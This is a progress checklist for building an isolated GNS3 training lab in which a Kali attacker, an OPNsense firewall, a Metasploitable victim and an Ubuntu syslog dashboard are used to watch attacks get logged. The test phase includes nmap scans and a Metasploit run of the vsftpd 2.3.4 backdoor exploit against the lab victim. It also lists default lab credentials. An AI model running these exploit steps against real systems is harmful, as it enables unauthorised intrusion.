# GNS3 Attack Lab - Setup Checklist & Progress Tracker

**Date Started**: November 9, 2025  
**Lab Name**: Attack-Defense-Monitor Lab  
**Goal**: Complete working lab in 3 hours

---

## ✅ Phase 1: Prerequisites (15 minutes)

### Host System Ready?
- [ ] **GNS3 Installed** (version: ______)
- [ ] **VMware Workstation/VirtualBox** installed
- [ ] **Host RAM**: 16GB+ available
- [ ] **Disk Space**: 100GB+ free
- [ ] **Virtualization**: Enabled in BIOS (VT-x/AMD-V)

### VM Images Downloaded?
- [ ] **Kali Linux** (~3GB) - Download: https://www.kali.org/get-kali/
- [ ] **OPNsense** (~500MB) - Download: https://opnsense.org/download/
- [ ] **Metasploitable 2** (~800MB) - Download: https://sourceforge.net/projects/metasploitable/
- [ ] **Ubuntu Server 22.04** (~1.5GB) - Download: https://ubuntu.com/download/server

---

## ✅ Phase 2: Import VMs to GNS3 (30 minutes)

### Kali Linux (Attacker)
- [ ] Created VM in VMware/VirtualBox
  - Name: `Kali_Attacker`
  - RAM: 2GB
  - CPU: 2 cores
  - Network: 1 adapter
- [ ] Imported to GNS3
  - Edit → Preferences → VMware/VirtualBox VMs → New
  - Selected Kali VM
  - Verified 1 network adapter enabled

### OPNsense (Firewall)
- [ ] Created VM in VMware/VirtualBox
  - Name: `OPNsense_Firewall`
  - RAM: 2GB
  - CPU: 2 cores
  - Network: **3 adapters** (IMPORTANT!)
- [ ] Imported to GNS3
  - Added via Preferences
  - Verified 3 network adapters enabled (em0, em1, em2)

### Metasploitable (Victim)
- [ ] Created VM in VMware/VirtualBox
  - Name: `Metasploitable_Victim`
  - RAM: 512MB
  - CPU: 1 core
  - Network: 1 adapter
- [ ] Imported to GNS3
  - Added via Preferences
  - Verified 1 adapter enabled

### Ubuntu Server (Log Server)
- [ ] Installed Ubuntu Server 22.04
  - Name: `Log_Server`
  - RAM: 2GB
  - CPU: 2 cores
  - Network: 1 adapter
  - Selected: OpenSSH server during install
- [ ] Imported to GNS3
  - Added via Preferences

---

## ✅ Phase 3: Build GNS3 Topology (30 minutes)

### Create Project
- [ ] File → New Blank Project
- [ ] Name: `Attack_Lab`
- [ ] Saved successfully

### Add Devices to Workspace
- [ ] Added 3x Ethernet Switch
  - Switch1 (Attack Network)
  - Switch2 (Victim Network)
  - Switch3 (Management Network)
- [ ] Added Kali VM to workspace
- [ ] Added OPNsense VM to workspace
- [ ] Added Metasploitable VM to workspace
- [ ] Added Ubuntu VM to workspace

### Make Connections
```
Attack Network (Switch1):
```
- [ ] Kali eth0 → Switch1
- [ ] OPNsense em0 (WAN) → Switch1

```
Victim Network (Switch2):
```
- [ ] Metasploitable eth0 → Switch2
- [ ] OPNsense em1 (LAN) → Switch2

```
Management Network (Switch3):
```
- [ ] Ubuntu eth0 → Switch3
- [ ] OPNsense em2 (OPT1) → Switch3

### Start All VMs
- [ ] Right-click Kali → Start
- [ ] Right-click OPNsense → Start
- [ ] Right-click Metasploitable → Start
- [ ] Right-click Ubuntu → Start
- [ ] All VMs booted successfully

---

## ✅ Phase 4: Configure Network IPs (45 minutes)

### OPNsense Firewall (Console)
- [ ] Logged in as: `installer` / `opnsense`
- [ ] Ran installation (UFS filesystem)
- [ ] Rebooted
- [ ] Logged in as: `root`
- [ ] Assigned interfaces:
  - WAN: em0
  - LAN: em1
  - OPT1: em2
- [ ] Configured WAN (em0):
  - IP: 192.168.1.1/24
  - Gateway: None
  - DHCP: No
- [ ] Configured LAN (em1):
  - IP: 192.168.2.1/24
  - DHCP: Yes (192.168.2.100-200)
- [ ] Configured OPT1 (em2):
  - IP: 192.168.50.20/24
  - DHCP: No

### Kali Linux (Attacker)
- [ ] Logged in as: `kali` / `kali`
- [ ] Configured static IP:
  ```bash
  sudo ip addr add 192.168.1.10/24 dev eth0
  sudo ip link set eth0 up
  sudo ip route add default via 192.168.1.1
  ```
- [ ] Made permanent in /etc/network/interfaces
- [ ] Tested: `ip addr` shows 192.168.1.10

### Metasploitable (Victim)
- [ ] Logged in as: `msfadmin` / `msfadmin`
- [ ] Configured static IP:
  ```bash
  sudo ifconfig eth0 192.168.2.100 netmask 255.255.255.0 up
  sudo route add default gw 192.168.2.1
  ```
- [ ] Made permanent in /etc/network/interfaces
- [ ] Tested: `ifconfig` shows 192.168.2.100

### Ubuntu Log Server
- [ ] Logged in
- [ ] Configured static IP via netplan:
  ```yaml
  network:
    version: 2
    ethernets:
      ens160:
        addresses: [192.168.50.10/24]
        nameservers:
          addresses: [8.8.8.8]
  ```
- [ ] Applied: `sudo netplan apply`
- [ ] Tested: `ip addr` shows 192.168.50.10

### Test Connectivity
- [ ] From Kali: `ping 192.168.1.1` (OPNsense WAN) ✅
- [ ] From Kali: `ping 192.168.2.100` (Metasploitable through firewall) ✅
- [ ] From Ubuntu: `ping 192.168.50.20` (OPNsense Management) ✅
- [ ] All pings successful!

---

## ✅ Phase 5: Configure OPNsense Firewall (30 minutes)

### Access Web Interface
- [ ] Opened browser to: https://192.168.50.20
- [ ] Logged in as: `root` / (password)
- [ ] Accepted security warning (self-signed cert)

### Complete Setup Wizard
- [ ] Set hostname: `firewall`
- [ ] Set domain: `lab.local`
- [ ] Set DNS: 8.8.8.8
- [ ] Set timezone
- [ ] Changed admin password (optional but recommended)
- [ ] Completed wizard

### Configure Syslog
- [ ] Navigated to: System → Settings → Logging / Targets
- [ ] Clicked **Add** (Remote Syslog Servers)
- [ ] Configured:
  - Enabled: ✅
  - Transport: UDP(4)
  - Application: All
  - Levels: All
  - Facilities: All
  - Hostname: `192.168.50.10`
  - Port: `514`
  - Description: `Lab Log Server`
- [ ] Clicked **Save**

### Enable Firewall Logging
- [ ] Navigated to: Firewall → Settings → Advanced
- [ ] Enabled:
  - ✅ Log packets matched by the default pass rules
  - ✅ Log packets blocked by the default block rules
- [ ] Clicked **Save**

### Create Firewall Rules (WAN)
Navigate to: Firewall → Rules → WAN

- [ ] **Rule 1: Allow ICMP (logged)**
  - Action: Pass
  - Protocol: ICMP
  - Source: any
  - Destination: any
  - Log: ✅
  - Description: "Allow ICMP - Testing"
  - Created ✅

- [ ] **Rule 2: Allow HTTP (logged)**
  - Action: Pass
  - Protocol: TCP
  - Destination Port: 80
  - Log: ✅
  - Description: "Allow HTTP"
  - Created ✅

- [ ] **Rule 3: Block SSH (logged)**
  - Action: Block
  - Protocol: TCP
  - Destination Port: 22
  - Log: ✅
  - Description: "Block SSH - Demo"
  - Created ✅

- [ ] **Rule 4: Block Telnet (logged)**
  - Action: Block
  - Protocol: TCP
  - Destination Port: 23
  - Log: ✅
  - Description: "Block Telnet - Demo"
  - Created ✅

- [ ] Clicked **Apply Changes**

---

## ✅ Phase 6: Set Up Log Server + Dashboard (45 minutes)

### Transfer Files to Ubuntu
- [ ] Copied `setup_log_server.sh` to Ubuntu
- [ ] Copied `realtime_log_dashboard.py` to Ubuntu
- [ ] Copied `templates/dashboard.html` to Ubuntu

Method used:
```bash
# From Windows host (using SCP or copy/paste)
scp setup_log_server.sh username@192.168.50.10:/tmp/
scp realtime_log_dashboard.py username@192.168.50.10:/tmp/
scp -r templates username@192.168.50.10:/tmp/
```

### Run Setup Script
- [ ] On Ubuntu: `cd /tmp`
- [ ] Made executable: `chmod +x setup_log_server.sh`
- [ ] Ran script: `sudo bash setup_log_server.sh`
- [ ] Script completed without errors
- [ ] Waited ~10 minutes for installation

### Verify Services
- [ ] Checked rsyslog: `sudo systemctl status rsyslog` → Running ✅
- [ ] Checked dashboard: `sudo systemctl status firewall-dashboard` → Running ✅
- [ ] Checked ports: `sudo netstat -tulpn | grep -E "514|5000"` → Listening ✅

### Send Test Log
- [ ] From Ubuntu: `logger -n 192.168.50.10 -P 514 "Test message"`
- [ ] Checked: `sudo tail /var/log/syslog | grep "Test message"` → Found ✅

---

## ✅ Phase 7: Test Dashboard & Attacks (30 minutes)

### Access Dashboard
- [ ] Opened browser to: http://192.168.50.10:5000
- [ ] Dashboard loads successfully ✅
- [ ] Log display area visible ✅

### Test 1: Ping (Allowed Traffic)
From Kali:
```bash
ping -c 5 192.168.2.100
```
- [ ] Ping successful
- [ ] **Green logs** appeared in dashboard ✅

### Test 2: Port Scan
From Kali:
```bash
nmap -p 1-100 192.168.2.100
```
- [ ] Scan completed
- [ ] Hundreds of log entries appeared ✅
- [ ] Dashboard detected port scan ✅

### Test 3: Blocked Service (SSH)
From Kali:
```bash
ssh 192.168.2.100
```
- [ ] Connection blocked
- [ ] **Red log entry** appeared (blocked) ✅

### Test 4: Allowed Service (HTTP)
From Kali:
```bash
curl http://192.168.2.100
```
- [ ] HTTP response received
- [ ] **Green log entry** appeared (allowed) ✅

### Test 5: Metasploit Exploit
From Kali:
```bash
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.2.100
set LHOST 192.168.1.10
exploit
```
- [ ] Exploit ran
- [ ] FTP connections logged in dashboard ✅

### Dashboard Features Working
- [ ] Real-time log streaming ✅
- [ ] Color-coded events (red/green) ✅
- [ ] Statistics updating ✅
- [ ] Top attackers displayed ✅
- [ ] Top ports displayed ✅
- [ ] Auto-scroll working ✅

---

## 🎉 Lab Completion Status

### Core Functionality
- [ ] Kali can attack Metasploitable
- [ ] OPNsense filters and logs traffic
- [ ] Logs appear in real-time on dashboard
- [ ] Attack detection working
- [ ] Statistics accurate

### Demo Ready?
- [ ] 5-minute demo script prepared
- [ ] Attack scenarios tested
- [ ] Screenshots/recording ready
- [ ] All components working reliably

---

## 📊 Network Diagram (Reference)

```
                    [Web Dashboard]
                    192.168.50.10:5000
                    ↑ (syslog UDP 514)
                    |
    [Kali] ----→ [OPNsense] ----→ [Metasploitable]
    .1.10    WAN:.1.1  LAN:.2.1      .2.100
                MGT:.50.20
```

---

## 🛠️ Troubleshooting Log

### Issues Encountered
| Issue | Solution | Status |
|-------|----------|--------|
| | | |
| | | |
| | | |

---

## 📝 Next Steps After Completion

- [ ] Add IDS/IPS (Suricata in OPNsense)
- [ ] Configure email alerts
- [ ] Add traffic graphs
- [ ] Add geo-IP tracking
- [ ] Create student worksheet
- [ ] Record demo video
- [ ] Document for students

---

## ⏱️ Time Tracking

| Phase | Estimated | Actual | Notes |
|-------|-----------|--------|-------|
| Prerequisites | 15 min | ___ min | |
| Import VMs | 30 min | ___ min | |
| Build Topology | 30 min | ___ min | |
| Network Config | 45 min | ___ min | |
| Firewall Config | 30 min | ___ min | |
| Log Server Setup | 45 min | ___ min | |
| Testing | 30 min | ___ min | |
| **Total** | **3h 45m** | **___ h** | |

---

**Status**: 🔄 In Progress  
**Last Updated**: November 9, 2025  
**Completion**: ___%

---

## Quick Reference Commands

### On Kali (Attacker)
```bash
# Test connectivity
ping 192.168.2.100

# Port scan
nmap -p 1-1000 192.168.2.100

# Service scan
nmap -sV 192.168.2.100

# Try SSH (blocked)
ssh 192.168.2.100

# Try HTTP (allowed)
curl http://192.168.2.100

# Metasploit
msfconsole
```

### On Ubuntu (Log Server)
```bash
# Check dashboard
sudo systemctl status firewall-dashboard

# Monitor logs
sudo tail -f /var/log/firewall.log

# Or use script
monitor-logs.sh

# View statistics
log-stats.sh

# Send test log
logger -n 192.168.50.10 -P 514 "Test message"
```

### On OPNsense (Web GUI)
```
Access: https://192.168.50.20
User: root
View Logs: System → Log Files → Firewall
View Rules: Firewall → Rules → WAN
View States: Firewall → Diagnostics → States
```

---

**Ready to start? Let's go! 🚀**









